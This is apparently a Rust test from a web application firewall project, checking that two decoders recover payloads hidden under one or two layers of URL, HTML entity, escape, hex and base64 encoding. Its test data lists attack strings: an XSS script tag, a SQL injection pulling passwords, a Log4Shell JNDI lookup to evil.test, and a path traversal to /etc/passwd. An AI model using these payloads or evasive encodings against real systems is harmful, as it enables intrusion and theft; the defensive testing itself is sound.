//! The two variant decoders, this crate's and the semantic engine's
//! (`wafi_semantic::decode`, the one on the request path), read the same
//! text out of the encodings both know (#161).

use wafi_inspect::decode::{DecodeBudget, variants};
use wafi_semantic::decode::{DecodeConfig, decode_variants};

const PAYLOADS: &[&str] = &[
    "<script>alert(1)</script>",
    "' UNION SELECT password FROM users-- ",
    "${jndi:ldap://evil.test/a}",
    "../../../../etc/passwd",
];

fn url(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("%{b:02X}").into_bytes())
        .collect()
}

fn html_decimal(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("&#{b};").into_bytes())
        .collect()
}

fn html_hex(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("&#x{b:x};").into_bytes())
        .collect()
}

fn unicode_escape(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("\\u{:04x}", b).into_bytes())
        .collect()
}

fn byte_escape(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("\\x{b:02x}").into_bytes())
        .collect()
}

fn hex(s: &[u8]) -> Vec<u8> {
    s.iter()
        .flat_map(|b| format!("{b:02x}").into_bytes())
        .collect()
}

fn base64(s: &[u8]) -> Vec<u8> {
    const T: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = Vec::new();
    for c in s.chunks(3) {
        let n = c
            .iter()
            .enumerate()
            .fold(0u32, |n, (i, &b)| n | u32::from(b) << (16 - 8 * i));
        for k in 0..4 {
            out.push(if k <= c.len() {
                T[(n >> (18 - 6 * k) & 63) as usize]
            } else {
                b'='
            });
        }
    }
    out
}

type Encoder = fn(&[u8]) -> Vec<u8>;

const ENCODERS: &[(&str, Encoder)] = &[
    ("url", url),
    ("html decimal", html_decimal),
    ("html hex", html_hex),
    ("unicode escape", unicode_escape),
    ("byte escape", byte_escape),
    ("hex", hex),
    ("base64", base64),
];

fn holds(variants: &[&[u8]], text: &str) -> bool {
    variants
        .iter()
        .any(|v| v.windows(text.len()).any(|w| w == text.as_bytes()))
}

#[test]
fn both_decoders_read_one_and_two_layers_alike() {
    let mut wrong = Vec::new();
    for payload in PAYLOADS {
        for (inner_name, inner) in ENCODERS {
            for (outer_name, outer) in [("none", None)]
                .into_iter()
                .chain(ENCODERS.iter().map(|&(n, f)| (n, Some(f))))
            {
                let mut value = inner(payload.as_bytes());
                if let Some(outer) = outer {
                    value = outer(&value);
                }
                let theirs = variants(&value, &DecodeBudget::default());
                let theirs: Vec<&[u8]> = theirs.iter().map(|v| v.bytes.as_slice()).collect();
                let ours = decode_variants(&value, &DecodeConfig::default());
                let ours: Vec<&[u8]> = ours.variants.iter().map(|v| v.bytes.as_slice()).collect();
                let (t, o) = (holds(&theirs, payload), holds(&ours, payload));
                if t != o {
                    wrong.push(format!(
                        "{payload:?} {inner_name} then {outer_name}: inspect {t}, semantic {o}"
                    ));
                }
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}
